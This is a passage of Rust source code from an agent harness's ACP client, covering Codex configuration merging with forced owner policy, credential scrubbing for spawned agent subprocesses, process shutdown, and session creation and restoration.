    /// `_goose/unstable/session/steer` method to inject a message into an
    /// in-flight turn without cancelling it.
    ///
    /// `None` until the first `session_info_update` arrives, or after the
    /// run clears (goose/buzz-agent emit `activeRunId: null` at end of turn).
    /// Other agents may leave this unset — readers must treat `None` as
    /// "no active run to steer into" and fall back to cancel+merge.
    active_run_id: Option<String>,
    /// Per-turn channel for receiving goose-native non-cancelling steer
    /// requests from the main loop. Installed by
    /// [`install_steer_rx`](Self::install_steer_rx) at dispatch and
    /// consumed (via `take()`) by `session_prompt_with_idle_timeout` so it
    /// is dropped at scope exit alongside the turn it served. `None`
    /// outside of a goose-native turn — the read loop's steer arm is
    /// disabled in that case.
    steer_rx: Option<tokio::sync::mpsc::Receiver<crate::pool::SteerRequest>>,
    /// Per-turn clock of time spent waiting on the person, shared with the
    /// main loop's lost-turn safety net. Installed by
    /// [`install_person_wait`](Self::install_person_wait) at dispatch; the
    /// read loop uses a copy, and the pool clears it when the turn ends
    /// ([`clear_person_wait`](Self::clear_person_wait)), so it serves exactly
    /// one turn.
    person_wait: Option<crate::person_wait::PersonWaitClock>,
    /// A cancel is draining the turn. Any request for the person that arrives
    /// now is answered at once (approval cancelled, question declined),
    /// without contacting the desktop: no card is raised, no clock moves.
    cancelling: bool,
    /// Usage tracker — accumulates cumulative token counts from
    /// `_goose/unstable/session/update` notifications and computes per-turn
    /// deltas. Both goose and buzz-agent emit this notification; goose gates
    /// on client capability advertisement, buzz-agent emits unconditionally.
    goose_usage: UsageTracker,
    /// Managed final-message chunks for the one currently active prompt.
    /// This is populated only from public ACP `agent_message_chunk` updates.
    final_message_capture: Option<FinalChunkAccumulator>,
    /// Private Codex continuity captures only explicitly typed final-answer chunks.
    private_codex_final_only: bool,
    /// Block types this turn already reported as dropped. ACP message and
    /// thought chunks carry only text through this host, and an image or audio
    /// block used to vanish without a word; now each kind says so once per
    /// turn, by type only — never a body.
    dropped_chunk_block_types: std::collections::BTreeSet<String>,
    /// Exact provider commands advertised by the current ACP session.
    /// Values include their canonical `/` or `$` prefix.
    available_commands: std::collections::BTreeSet<String>,
    /// Protocol requested for this runtime process. Existing Buzz runtimes
    /// remain on v2; native Hermes/OpenClaw bindings use the common v1 path.
    requested_protocol_version: u32,
    /// `session/close` is optional in ACP; only use it when advertised at initialize.
    session_close_supported: bool,
    session_load_supported: bool,
    session_resume_supported: bool,
    /// History emitted while restoring a provider session is not a new reply.
    restoring_session: Option<(String, usize)>,
    active_session_ids: std::collections::HashSet<String>,
}

fn requested_protocol_version(command: &str) -> u32 {
    match crate::config::normalize_agent_command_identity(command).as_str() {
        "hermes" | "openclaw" => 1,
        _ => 2,
    }
}

/// Recursively merge `overlay` into `base`, with `overlay` winning on scalar/shape
/// collisions.  When both sides have an object for the same key, the merge recurses so
/// unrelated nested keys from `base` are preserved.
fn deep_merge(
    base: &mut serde_json::Map<String, serde_json::Value>,
    overlay: serde_json::Map<String, serde_json::Value>,
) {
    for (k, overlay_val) in overlay {
        match base.get_mut(&k) {
            Some(serde_json::Value::Object(base_obj))
                if matches!(overlay_val, serde_json::Value::Object(_)) =>
            {
                // Both sides are objects — recurse to preserve unrelated nested keys.
                if let serde_json::Value::Object(overlay_obj) = overlay_val {
                    deep_merge(base_obj, overlay_obj);
                }
            }
            _ => {
                // Scalar, array, type mismatch, or new key — overlay wins.
                base.insert(k, overlay_val);
            }
        }
    }
}

/// Build the merged `CODEX_CONFIG` environment-variable value for a Codex agent spawn.
///
/// Returns `Some(json_string)` when `has_generated_codex_config` is true (Buzz injected a
/// `CODEX_CONFIG` entry via `codex_network_env()`), `None` otherwise.
///
/// # Merge contract (when `has_generated_codex_config` is true)
///
/// 1. **Persona base** — the first `CODEX_CONFIG` value in `extra_env` is taken as
///    the base object (all keys preserved, recursively).  When there is no persona entry,
///    the generated entry serves as the base.
/// 2. **Generated overlay** — all subsequent `CODEX_CONFIG` entries are deep-merged into
///    the base so unrelated nested persona keys survive.
/// 3. **Parent-env precedence** — if `parent_codex_config` is `Some`, its keys are
///    deep-merged into the result (parent wins on colliding keys at every nesting level;
///    unrelated keys from either side survive).
/// 4. **Forced overlay** — the owner's Codex tier (`BUZZ_ACP_CODEX_POLICY`, carried in
///    `extra_env`) and `sandbox_workspace_write.network_access = true` are applied last,
///    so neither a persona nor a parent `CODEX_CONFIG` can lower the tier or close the
///    relay.
///
/// When `has_generated_codex_config` is false, the function returns `None` and the
/// caller handles any persona-supplied `CODEX_CONFIG` with ordinary operator-wins
/// semantics (no merging, no sandbox widening).
///
/// # Errors
///
/// Returns `Err(AcpError::Protocol)` when `has_generated_codex_config` is true and any
/// `CODEX_CONFIG` value is not valid JSON or is not a JSON object, or when
/// `sandbox_workspace_write` is present but not an object after all merges.
pub(crate) fn build_codex_config_env(
    extra_env: &[(String, String)],
    parent_codex_config: Option<&str>,
    has_generated_codex_config: bool,
) -> Result<Option<String>, AcpError> {
    // Without an explicit Buzz-generated overlay signal, skip the merge entirely.
    // Any persona CODEX_CONFIG is handled by the caller with operator-wins semantics.
    if !has_generated_codex_config {
        return Ok(None);
    }

    // Collect all CODEX_CONFIG entries from extra_env in order.
    let codex_entries: Vec<&str> = extra_env
        .iter()
        .filter(|(k, _)| k == "CODEX_CONFIG")
        .map(|(_, v)| v.as_str())
        .collect();

    if codex_entries.is_empty() {
        // has_generated_codex_config is true but no entry in extra_env — shouldn't
        // happen in practice, but treat as no-op rather than panic.
        return Ok(None);
    }

    // Parse all entries; first one is the persona base (or the generated entry if no
    // persona CODEX_CONFIG was set), rest are additional generated entries.
    let mut parsed_entries: Vec<serde_json::Map<String, serde_json::Value>> = Vec::new();
    for (i, raw) in codex_entries.iter().enumerate() {
        match serde_json::from_str::<serde_json::Value>(raw) {
            Ok(serde_json::Value::Object(obj)) => parsed_entries.push(obj),
            Ok(_) => {
                let source = if i == 0 { "persona" } else { "generated" };
                return Err(AcpError::Protocol(format!(
                    "CODEX_CONFIG {source} value is valid JSON but not an object"
                )));
            }
            Err(e) => {
                let source = if i == 0 { "persona" } else { "generated" };
                return Err(AcpError::Protocol(format!(
                    "CODEX_CONFIG {source} value is not valid JSON: {e}"
                )));
            }
        }
    }

    // Start from first entry, deep-merge remaining entries.
    let mut base = parsed_entries.remove(0);
    for overlay in parsed_entries {
        deep_merge(&mut base, overlay);
    }

    // Deep-merge parent env (parent wins on colliding keys at every nesting level).
    if let Some(parent_raw) = parent_codex_config {
        match serde_json::from_str::<serde_json::Value>(parent_raw) {
            Ok(serde_json::Value::Object(parent_obj)) => {
                deep_merge(&mut base, parent_obj);
            }
            Ok(_) => {
                return Err(AcpError::Protocol(
                    "CODEX_CONFIG in parent environment is valid JSON but not an object".into(),
                ));
            }
            Err(e) => {
                return Err(AcpError::Protocol(format!(
                    "CODEX_CONFIG in parent environment is not valid JSON: {e}"
                )));
            }
        }
    }

    // The owner's tier is a forced overlay: it lands after the parent merge so
    // an operator's own CODEX_CONFIG cannot lower it.
    apply_forced_codex_policy(&mut base, forced_codex_policy(extra_env)?.as_ref());

    // Force sandbox_workspace_write.network_access = true (our invariant, always wins).
    let sws_entry = base
        .entry("sandbox_workspace_write")
        .or_insert_with(|| serde_json::json!({}));
    match sws_entry {
        serde_json::Value::Object(sws_obj) => {
            sws_obj.insert("network_access".to_string(), serde_json::Value::Bool(true));
        }
        other => {
            return Err(AcpError::Protocol(format!(
                "CODEX_CONFIG sandbox_workspace_write is not an object (got {}); \
                 cannot set network_access=true",
                other
            )));
        }
    }

    Ok(Some(serde_json::Value::Object(base).to_string()))
}

/// Apply an internal Codex worker's final override after the ordinary
/// persona/generated/parent merge. The normal spawn path never calls this.
fn merge_final_codex_overlay(
    merged: Option<String>,
    overlay: &serde_json::Value,
    forced_policy: Option<&serde_json::Map<String, serde_json::Value>>,
) -> Result<String, AcpError> {
    let Some(merged) = merged else {
        return Err(AcpError::Protocol(
            "internal Codex overlay requires generated Codex configuration".into(),
        ));
    };
    let mut base = serde_json::from_str::<serde_json::Map<String, serde_json::Value>>(&merged)?;
    let Some(overlay) = overlay.as_object() else {
        return Err(AcpError::Protocol(
            "internal Codex overlay must be an object".into(),
        ));
    };
    deep_merge(&mut base, overlay.clone());
    // This override is only for a disposable private worker's tools. It must
    // undo neither the owner's tier nor the original relay-connectivity
    // guarantee, so both forced overlays are re-applied on top of it.
    apply_forced_codex_policy(&mut base, forced_policy);
    let Some(sandbox) = base
        .get_mut("sandbox_workspace_write")
        .and_then(serde_json::Value::as_object_mut)
    else {
        return Err(AcpError::Protocol(
            "internal Codex overlay replaced sandbox configuration".into(),
        ));
    };
    sandbox.insert("network_access".into(), serde_json::Value::Bool(true));
    Ok(serde_json::Value::Object(base).to_string())
}

/// The owner's forced Codex tier, as it travels in `extra_env`.
///
/// `Config` has already validated the value; a malformed one here means the
/// harness's own env was tampered with between config and spawn, which is a
/// protocol error rather than something to silently drop.
fn forced_codex_policy(
    extra_env: &[(String, String)],
) -> Result<Option<serde_json::Map<String, serde_json::Value>>, AcpError> {
    let Some((_, raw)) = extra_env
        .iter()
        .find(|(key, _)| key == crate::config::CODEX_POLICY_ENV)
    else {
        return Ok(None);
    };
    crate::config::parse_codex_policy_overlay(raw)
        .map(Some)
        .map_err(|error| AcpError::Protocol(error.to_string()))
}

/// Write the forced tier's keys over whatever the merge produced.
fn apply_forced_codex_policy(
    base: &mut serde_json::Map<String, serde_json::Value>,
    forced_policy: Option<&serde_json::Map<String, serde_json::Value>>,
) {
    let Some(policy) = forced_policy else {
        return;
    };
    for (key, value) in policy {
        base.insert(key.clone(), value.clone());
    }
}

fn build_client_capabilities() -> serde_json::Value {
    serde_json::json!({
        // Signal to ACP adapters that Buzz can hand users to terminal-native
        // auth flows. Adapters decide which auth methods to expose; Buzz does
        // not hardcode vendor login commands from this capability.
        "auth": {
            "terminal": true
        },
        // Signal to goose that we handle `_goose/unstable/session/update`
        // notifications. Without this the custom notification is suppressed
        // on goose's side and usage data is never emitted.
        "_meta": {
            "goose": {
                "customNotifications": true
            },
            // Non-standard extension used by claude-agent-acp to advertise the
            // exact terminal login argv for subscription auth. Unknown `_meta`
            // keys are ignored by other adapters.
            "terminal-auth": true
        }
    })
}

impl AcpClient {
    /// The retained adapter child identity, for same-session ownership checks.
    pub(crate) fn owned_process_id(&self) -> Option<u32> {
        self.child.id()
    }
    /// Kill the agent subprocess and wait for it to exit (no zombies).
    ///
    /// `Drop` only calls `start_kill()` (sends SIGKILL but doesn't reap).
    /// Call this when you need guaranteed cleanup — e.g., in `run_models`
    /// before process exit.
    pub async fn shutdown(&mut self) {
        // Kill the entire process group when possible. The child was spawned
        // with process_group(0), so its PID == its PGID. Killing the group
        // ensures subprocesses (MCP servers, tool processes) are cleaned up
        // rather than orphaned to init.
        //
        // Falls back to start_kill() (direct child only) on non-Unix or if
        // the child has been polled to completion (id() returns None).
        match self.child.id() {
            Some(pid) if kill_process_group(pid) => {}
            _ => {
                let _ = self.child.start_kill();
            }
        }
        // Bounded wait: if the child doesn't exit within 5s after SIGKILL,
        // give up and let Drop/OS handle it. An unbounded wait here would
        // wedge the harness during respawn or shutdown if a child is stuck.
        match tokio::time::timeout(std::time::Duration::from_secs(5), self.child.wait()).await {
            Ok(Ok(_)) => {}
            Ok(Err(e)) => tracing::debug!("child wait error after kill: {e}"),
            Err(_) => tracing::warn!("child did not exit within 5s after SIGKILL — abandoning"),
        }
    }

    /// Let a Codex ACP adapter observe stdin EOF and stop its app-server and
    /// MCP children before the process-group kill fallback. The installed
    /// adapter performs that cleanup on EOF with its own two-second limit.
    pub async fn shutdown_after_session_close(&mut self) {
        // The worker owns this process group even if its direct child exits
        // first. Some same-group helpers can outlive adapter EOF and reparent
        // to init, so retain the PGID before wait() clears child.id().
        let worker_group = self.child.id();
        // Tokio's pipe shutdown does not close the underlying write handle.
        // Drop it so the adapter actually receives EOF.
        if self.stdin.take().is_some() {
            match tokio::time::timeout(std::time::Duration::from_secs(4), self.child.wait()).await {
                Ok(Ok(_)) => {
                    if let Some(group) = worker_group {
                        let _ = kill_process_group(group);
                    }
                    return;
                }
                Ok(Err(error)) => tracing::warn!("graceful ACP worker wait failed: {error}"),
                Err(_) => tracing::warn!("graceful ACP worker shutdown timed out"),
            }
        }
        self.shutdown().await;
    }

    /// Spawn the agent binary as a subprocess and connect to its stdio pipes.
    ///
    /// `has_generated_codex_config` must be true when `codex_network_env()` successfully
    /// injected a `CODEX_CONFIG` entry into `extra_env`.  The spawn path uses it to
    /// trigger the recursive merge + forced `network_access=true` in
    /// `build_codex_config_env`.  Pass `false` for test spawns and non-Codex agents.
    ///
    /// After spawning, call [`initialize`](Self::initialize) before any other method.
    pub async fn spawn(
        command: &str,
        args: &[String],
        extra_env: &[(String, String)],
        has_generated_codex_config: bool,
    ) -> Result<Self, AcpError> {
        Self::spawn_with_descendant_isolation(
            command,
            args,
            extra_env,
            has_generated_codex_config,
            false,
            None,
        )
        .await
    }

    /// Spawn a model/runtime child for a Luca-managed resident.
    ///
    /// Unlike [`Self::spawn`], this explicitly strips every signing credential
    /// and broker bootstrap coordinate from the child and all of its
    /// descendants. Keeping the entry points separate preserves ordinary Buzz
    /// legacy behavior.
    pub async fn spawn_managed(
        command: &str,
        args: &[String],
        extra_env: &[(String, String)],
        has_generated_codex_config: bool,
    ) -> Result<Self, AcpError> {
        Self::spawn_with_descendant_isolation(
            command,
            args,
            extra_env,
            has_generated_codex_config,
            true,
            None,
        )
        .await
    }

    /// Spawn a disposable managed Codex worker with one final process-local
    /// `CODEX_CONFIG` overlay. Ordinary resident workers never call this path.
    pub async fn spawn_managed_with_final_codex_overlay(
        command: &str,
        args: &[String],
        extra_env: &[(String, String)],
        has_generated_codex_config: bool,
        overlay: &serde_json::Value,
    ) -> Result<Self, AcpError> {
        Self::spawn_with_descendant_isolation(
            command,
            args,
            extra_env,
            has_generated_codex_config,
            true,
            Some(overlay),
        )
        .await
    }

    async fn spawn_with_descendant_isolation(
        command: &str,
        args: &[String],
        extra_env: &[(String, String)],
        has_generated_codex_config: bool,
        managed_identity: bool,
        final_codex_overlay: Option<&serde_json::Value>,
    ) -> Result<Self, AcpError> {
        use std::process::Stdio;

        // Consume the inherited desktop permission bootstrap before creating
        // any model/tool descendant. `from_inherited_fd` duplicates the socket
        // with close-on-exec and closes the original descriptor, so the child
        // spawned below cannot inherit local approval authority.
        #[cfg(unix)]
        let managed_permission = if managed_identity {
            ManagedPermissionClient::from_inherited_fd()?
        } else {
            None
        };
        if managed_identity {
            crate::continuity_provider::prepare_inherited_managed_continuity();
        }

        let mut cmd = tokio::process::Command::new(command);
        cmd.args(args)
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            // Inherit stderr so agent logs are visible in the harness terminal.
            .stderr(Stdio::inherit())
            // Ensure the child is killed when the AcpClient is dropped (best-effort).
            // Callers MUST still call shutdown().await for guaranteed cleanup.
            .kill_on_drop(true);
        // The managed broker lives only on the harness's inherited stdin.
        // Model/runtime children always receive a replacement pipe above and
        // inherit neither credentials nor managed bootstrap coordinates.
        scrub_luca_descendant_environment(&mut cmd, managed_identity);

        // Per-persona env vars (e.g., GOOSE_PROVIDER, BUZZ_AGENT_PROVIDER).
        // For most keys, operator precedence wins: skip injection if already set
        // in the parent environment.
        //
        // CODEX_CONFIG is handled specially via build_codex_config_env:
        //   • has_generated_codex_config=true: merge all CODEX_CONFIG entries + parent
        //     recursively and force network_access=true.
        //   • has_generated_codex_config=false: return None; any persona-supplied
        //     CODEX_CONFIG falls through to the normal operator-wins loop below.
        let has_codex_config = extra_env.iter().any(|(k, _)| k == "CODEX_CONFIG");
        let parent_codex_config = if has_generated_codex_config && has_codex_config {
            std::env::var("CODEX_CONFIG").ok()
        } else {
            None
        };
        let codex_config_value = build_codex_config_env(
            extra_env,
            parent_codex_config.as_deref(),
            has_generated_codex_config,
        )?;
        let forced_codex_policy = forced_codex_policy(extra_env)?;
        let codex_config_value = match final_codex_overlay {
            Some(overlay) => Some(merge_final_codex_overlay(
                codex_config_value,
                overlay,
                forced_codex_policy.as_ref(),
            )?),
            None => codex_config_value,
        };
        // When the merge path was not taken (None returned), any persona CODEX_CONFIG
        // entry falls through to the standard operator-wins treatment below.
        let codex_merge_active = codex_config_value.is_some();

        for (key, value) in extra_env {
            if managed_identity && is_luca_descendant_forbidden_env(key) {
                continue;
            }
            if key == "CODEX_CONFIG" && codex_merge_active {
                // Handled by build_codex_config_env; skip here to avoid double-setting.
                continue;
            }
            if key == crate::config::CODEX_POLICY_ENV {
                // A harness-internal coordinate. It becomes the forced
                // CODEX_CONFIG keys and INITIAL_AGENT_MODE below; the runtime
                // child never sees the key itself.
                continue;
            }
            if std::env::var(key).is_err() {
                cmd.env(key, value);
            }
        }
        if let Some(merged) = codex_config_value {
            cmd.env("CODEX_CONFIG", merged);
        }
        // The adapter overrides CODEX_CONFIG's approval_policy and sandbox_mode
        // with its own session mode on every turn, so the tier has to be set
        // where the adapter reads it. Forced, not operator-wins: a parent
        // INITIAL_AGENT_MODE must not be able to raise a resident's tier.
        if let Some(policy) = forced_codex_policy.as_ref() {
            cmd.env(
                "INITIAL_AGENT_MODE",
                crate::config::codex_initial_agent_mode(policy),
            );
        }

        // Spawn the agent in its own process group so SIGKILL doesn't propagate
        // to the harness's own process group on Unix.
        // tokio::process::Command::process_group is a stable tokio API (no extra imports needed).
        #[cfg(unix)]
        cmd.process_group(0);

        let mut child = cmd.spawn()?;

        let stdin = child
            .stdin
            .take()
            .ok_or_else(|| AcpError::Protocol("failed to open agent stdin".into()))?;
        let stdout = child
            .stdout
            .take()
            .ok_or_else(|| AcpError::Protocol("failed to open agent stdout".into()))?;

        Ok(Self {
            child,
            stdin: Some(stdin),
            reader: FramedRead::new(stdout, LinesCodec::new_with_max_length(MAX_LINE_SIZE)),
            next_id: 0,
            pending_permission_id: None,
            permission_responded: false,
            #[cfg(unix)]
            managed_permission,
            managed_identity,
            deny_unmanaged_permissions: false,
            managed_turn_id: None,
            managed_conversation_id: None,
            managed_dispatch_receipt_id: None,
            permission_display_cache: PermissionDisplayCache::default(),
            last_prompt_id: None,
            current_hard_deadline: None,
            observer: None,
            observer_agent_index: None,
            observer_context: ObserverContext::default(),
            artifact_observer: ArtifactObserverState::default(),
            active_run_id: None,
            steer_rx: None,
            person_wait: None,
            cancelling: false,
            goose_usage: UsageTracker::default(),
            final_message_capture: None,
            dropped_chunk_block_types: std::collections::BTreeSet::new(),
            private_codex_final_only: false,
            available_commands: std::collections::BTreeSet::new(),
            requested_protocol_version: requested_protocol_version(command),
            session_close_supported: false,
            session_load_supported: false,
            session_resume_supported: false,
            restoring_session: None,
            active_session_ids: std::collections::HashSet::new(),
        })
    }

    /// Attach a local observer feed to this ACP client.
    pub fn set_observer(&mut self, observer: Option<ObserverHandle>, agent_index: usize) {
        self.observer = observer;
        self.observer_agent_index = Some(agent_index);
    }

    /// Update metadata that will be attached to subsequent raw wire events.
    pub fn set_observer_context(&mut self, context: ObserverContext) {
        self.observer_context = context;
    }

    /// Return a clone of the observer handle, if attached.
    pub(crate) fn observer_handle(&self) -> Option<ObserverHandle> {
        self.observer.clone()
    }

    /// Return the pool slot index for this agent process.
    pub(crate) fn observer_agent_index(&self) -> Option<usize> {
        self.observer_agent_index
    }

    pub(crate) fn is_advertised_command(&self, command: &str) -> bool {
        let Some(name) = command.split_whitespace().next() else {
            return false;
        };
        self.available_commands.contains(name)
    }

    /// Emit a semantic event to the local observer feed, if enabled.
    pub fn observe(&self, kind: impl Into<String>, payload: serde_json::Value) {
        if let Some(observer) = &self.observer {
            observer.emit(
                kind,
                self.observer_agent_index,
                &self.observer_context,
                payload,
            );
        }
    }

    fn observe_parse_error(&self, line: &str, error: &serde_json::Error) {
        let payload = if self.managed_identity {
            serde_json::json!({
                "lineBytes": line.len(),
                "error": error.to_string(),
                "bodyRedacted": true,
            })
        } else {
            serde_json::json!({
                "line": line,
                "error": error.to_string(),
            })
        };
        self.observe("acp_parse_error", payload);
    }

    fn trace_inbound_metadata(&self, msg: &serde_json::Value) {
        if !self.managed_identity {
            tracing::debug!(target: "acp::wire", "← {msg}");
            return;
        }
        let method = msg
            .get("method")
            .and_then(serde_json::Value::as_str)
            .unwrap_or("response");
        let update = msg
            .pointer("/params/update/sessionUpdate")
            .and_then(serde_json::Value::as_str)
            .unwrap_or("none");
        tracing::debug!(
            target: "acp::wire",
            method,
            update,
            bytes = serialized_len(msg),
            "managed ACP frame received"
        );
    }

    fn observe_inbound(&mut self, msg: &serde_json::Value) {
        if msg.get("method").and_then(|v| v.as_str()) == Some("elicitation/create") {
            // Questions and user answer fields belong only to the private
            // control channel, never to observer/conversation publication.
            self.observe("acp_read", serde_json::json!({"method":"elicitation/create","id":msg.get("id"),"params":{"redacted":true}}));
            return;
        }
        let payload = if self.managed_identity {
            observer_payload_for_managed_read(msg, &mut self.artifact_observer)
        } else {
            msg.clone()
        };
        self.observe("acp_read", payload);
    }

    /// Send the `initialize` request and return the agent's response result value.
    ///
    /// Must be called exactly once, before any other ACP method.
    /// The caller may inspect `agentCapabilities` in the returned value.
    pub async fn initialize(&mut self) -> Result<serde_json::Value, AcpError> {
        let mut params = build_initialize_params(self.requested_protocol_version);
        #[cfg(unix)]
        if self.managed_permission.is_some() && !self.deny_unmanaged_permissions {
            params["clientCapabilities"]["elicitation"] = serde_json::json!({"form":{}});
        }
        let result = self.send_request("initialize", params).await?;
        self.session_close_supported = result
            .pointer("/agentCapabilities/sessionCapabilities/close")
            .is_some_and(serde_json::Value::is_object);
        self.session_load_supported = result
            .pointer("/agentCapabilities/loadSession")
            .and_then(|v| v.as_bool())
            == Some(true);
        self.session_resume_supported = result
            .pointer("/agentCapabilities/sessionCapabilities/resume")
            .is_some_and(serde_json::Value::is_object);
        tracing::debug!(target: "acp::init", "initialize response: {result}");
        Ok(result)
    }

    /// Close a finished ACP session when the adapter advertises resource cleanup.
    /// Returns `false` for adapters without the optional capability.
    pub async fn session_close(&mut self, session_id: &str) -> Result<bool, AcpError> {
        if !self.session_close_supported {
            return Ok(false);
        }
        self.send_request(
            "session/close",
            serde_json::json!({ "sessionId": session_id }),
        )
        .await?;
        self.active_session_ids.remove(session_id);
        Ok(true)
    }

    /// Send the ACP `authenticate` request for an adapter-advertised method.
    pub async fn authenticate(&mut self, method_id: &str) -> Result<serde_json::Value, AcpError> {
        let params = serde_json::json!({
            "methodId": method_id,
        });
        self.send_request("authenticate", params).await
    }

    /// Send `session/new` and return the full response alongside the session ID.
    ///
    /// `cwd` must be an absolute path. `mcp_servers` may be empty.
    /// `system_prompt` is included in the request when `Some` — agents that
    /// support the field will use it; others ignore unknown fields per JSON-RPC.
    /// Callers use [`extract_model_config_options`] and [`extract_model_state`]
    /// to pull model info from the raw result.
    pub async fn session_new_full(
        &mut self,
        cwd: &str,
        mcp_servers: Vec<McpServer>,
        system_prompt: Option<&str>,
    ) -> Result<SessionNewResponse, AcpError> {
        self.session_new_full_with_meta(cwd, mcp_servers, system_prompt, None)
            .await
    }

    /// Send `session/new` with runtime-specific, non-secret routing metadata.
    pub async fn session_new_full_with_meta(
        &mut self,
        cwd: &str,
        mcp_servers: Vec<McpServer>,
        system_prompt: Option<&str>,
        meta: Option<serde_json::Value>,
    ) -> Result<SessionNewResponse, AcpError> {
        self.session_new_full_with_context(cwd, &[], mcp_servers, system_prompt, meta)
            .await
    }

    /// Send `session/new` with an explicitly capability-gated multi-root
    /// workspace. Callers must pass additional directories only when the
    /// initialize response advertised support.
    pub async fn session_new_full_with_context(
        &mut self,
        cwd: &str,
        additional_directories: &[String],
        mcp_servers: Vec<McpServer>,
        system_prompt: Option<&str>,
        meta: Option<serde_json::Value>,
    ) -> Result<SessionNewResponse, AcpError> {
        self.permission_display_cache.clear();
        if self.managed_identity
            && mcp_servers
                .iter()
                .any(|server| is_artifact_server_name(&server.name))
        {
            self.artifact_observer.guard_active = true;
        }
        let mut params = serde_json::json!({
            "cwd": cwd,
            "mcpServers": mcp_servers,
        });
        if !additional_directories.is_empty() {
            params["additionalDirectories"] = serde_json::Value::Array(
                additional_directories
                    .iter()
                    .cloned()
                    .map(serde_json::Value::String)
                    .collect(),
            );
        }
        if let Some(sp) = system_prompt {
            params["systemPrompt"] = serde_json::Value::String(sp.to_owned());
        }
        if let Some(meta) = meta {
            if !meta.is_object() {
                return Err(AcpError::Protocol(
                    "session metadata must be a JSON object".into(),
                ));
            }
            params["_meta"] = meta;
        }
        let result = self.send_request("session/new", params).await?;
        let session_id = result["sessionId"]
            .as_str()
            .ok_or_else(|| AcpError::Protocol("session/new response missing sessionId".into()))?
            .to_owned();
        self.active_session_ids.insert(session_id.clone());
        tracing::info!(target: "acp::session", "session created: {session_id}");
        Ok(SessionNewResponse {
            session_id,
            raw: result,
        })
    }

    /// Whether this adapter can restore a provider-owned conversation.
    pub(crate) fn supports_session_restore(&self, load_only: bool) -> bool {
        self.session_load_supported || (!load_only && self.session_resume_supported)
    }

    /// Reconnect to the same provider session with a freshly supplied tool projection.
    /// History replay is suppressed from live presentation and cannot request permission.
    /// `load_only` is used for adapters whose resume operation silently creates on a miss.
    #[allow(clippy::too_many_arguments)]
    pub(crate) async fn session_restore_full_with_context(
        &mut self,
        session_id: &str,
        cwd: &str,
        additional_directories: &[String],
        mcp_servers: Vec<McpServer>,
        system_prompt: Option<&str>,
        meta: Option<serde_json::Value>,
        load_only: bool,
    ) -> Result<(SessionNewResponse, usize), AcpError> {
        if session_id.is_empty()
            || session_id.len() > 512
            || session_id.chars().any(char::is_control)
        {
            return Err(AcpError::Protocol(
                "invalid stored provider session identifier".into(),
            ));
        }
        let method = if !load_only && self.session_resume_supported {
            "session/resume"
        } else if self.session_load_supported {
            "session/load"
        } else {
            return Err(AcpError::Protocol(
                "runtime does not advertise session restoration".into(),
            ));
        };
        if self.active_session_ids.contains(session_id) && !self.session_close(session_id).await? {
            self.shutdown().await;
            return Err(AcpError::Protocol(
                "runtime must restart before rebinding this saved session".into(),
            ));
        }
        self.permission_display_cache.clear();
        if self.managed_identity && mcp_servers.iter().any(|s| is_artifact_server_name(&s.name)) {
            self.artifact_observer.guard_active = true;
        }
        let mut params = serde_json::json!({
            "sessionId": session_id, "cwd": cwd, "mcpServers": mcp_servers,
        });
        if !additional_directories.is_empty() {
            params["additionalDirectories"] = serde_json::json!(additional_directories);
        }
        if let Some(prompt) = system_prompt {
            params["systemPrompt"] = serde_json::json!(prompt);
        }
        if let Some(meta) = meta {
            if !meta.is_object() {
                return Err(AcpError::Protocol(
                    "session metadata must be a JSON object".into(),
                ));
            }
            params["_meta"] = meta;
        }
        self.restoring_session = Some((session_id.to_owned(), 0));
        let result = self.send_request(method, params).await;
        // Keep replay suppression active through the bounded post-response drain.
        let result = match result {
            Ok(raw) => self.drain_restoration_frames().await.map(|_| raw),
            Err(error) => Err(error),
        };
        let replayed = self.restoring_session.take().map_or(0, |(_, count)| count);
        let raw = match result {
            Ok(raw) => raw,
            Err(error) => {
                // A late replay must never become the next turn's live output.
                self.shutdown().await;
                return Err(error);
            }
        };
        if raw
            .get("sessionId")
            .and_then(|v| v.as_str())
            .is_some_and(|id| id != session_id)
        {
            self.shutdown().await;
            return Err(AcpError::Protocol(
                "runtime replaced the requested session during restoration".into(),
            ));
        }
        self.active_session_ids.insert(session_id.to_owned());
        Ok((
            SessionNewResponse {
                session_id: session_id.to_owned(),
                raw,
            },
            replayed,
        ))
    }

    async fn consume_restoration_frame(
        &mut self,
        msg: &serde_json::Value,
    ) -> Result<bool, AcpError> {
        if self.restoring_session.is_some() && msg["method"] == "elicitation/create" {
            self.handle_input_request(msg, None, &mut Default::default())
                .await?;
            return Ok(true);
        }
        let Some((session_id, count)) = self.restoring_session.as_mut() else {
            return Ok(false);
        };
        if msg.get("method").and_then(|v| v.as_str()) == Some("session/request_permission") {
            if let Some(id) = msg.get("id") {
                self.write_ndjson(&serde_json::json!({
                    "jsonrpc":"2.0", "id":id, "result":{"outcome":{"outcome":"cancelled"}}
                }))
                .await?;
            }
            return Ok(true);
        }
        if msg.get("method").and_then(|v| v.as_str()) != Some("session/update") {
            return Ok(false);
        }
        if msg.pointer("/params/sessionId").and_then(|v| v.as_str()) != Some(session_id.as_str()) {
            return Ok(true);
        }
        let update = msg
            .pointer("/params/update/sessionUpdate")
            .and_then(|v| v.as_str())
            .unwrap_or("");
        if matches!(update, "agent_message_chunk" | "user_message_chunk") {
            *count = count.saturating_add(1);
        }
        // Configuration notifications still update the client; transcript/tool bodies do not.
        Ok(!matches!(
            update,
            "available_commands_update"
                | "config_option_update"
                | "current_mode_update"
                | "session_info_update"
        ))
    }

    async fn drain_restoration_frames(&mut self) -> Result<(), AcpError> {
        let deadline = tokio::time::Instant::now() + std::time::Duration::from_millis(100);
        loop {
            let remaining = deadline.saturating_duration_since(tokio::time::Instant::now());
            if remaining.is_zero() {
                return Ok(());
            }
            let line = match tokio::time::timeout(
                remaining.min(std::time::Duration::from_millis(20)),
                self.reader.next(),
            )
            .await
            {
                Ok(Some(Ok(line))) => line,
                Ok(Some(Err(_))) => {
                    return Err(AcpError::Protocol("invalid restoration frame".into()))
                }
                _ => return Ok(()),
            };
            let Ok(msg) = serde_json::from_str::<serde_json::Value>(&line) else {
                continue;
            };
            if !self.consume_restoration_frame(&msg).await? && msg["method"] == "session/update" {
                let _ = self.handle_session_update(&msg);
            }
        }
    }

    /// Send `session/new` and return only the `sessionId` string.
    ///
    /// Convenience wrapper around [`session_new_full`].
    #[allow(dead_code)] // Public API — callers outside the harness may use this.
    pub async fn session_new(
        &mut self,
        cwd: &str,
        mcp_servers: Vec<McpServer>,
        system_prompt: Option<&str>,
    ) -> Result<String, AcpError> {
        Ok(self
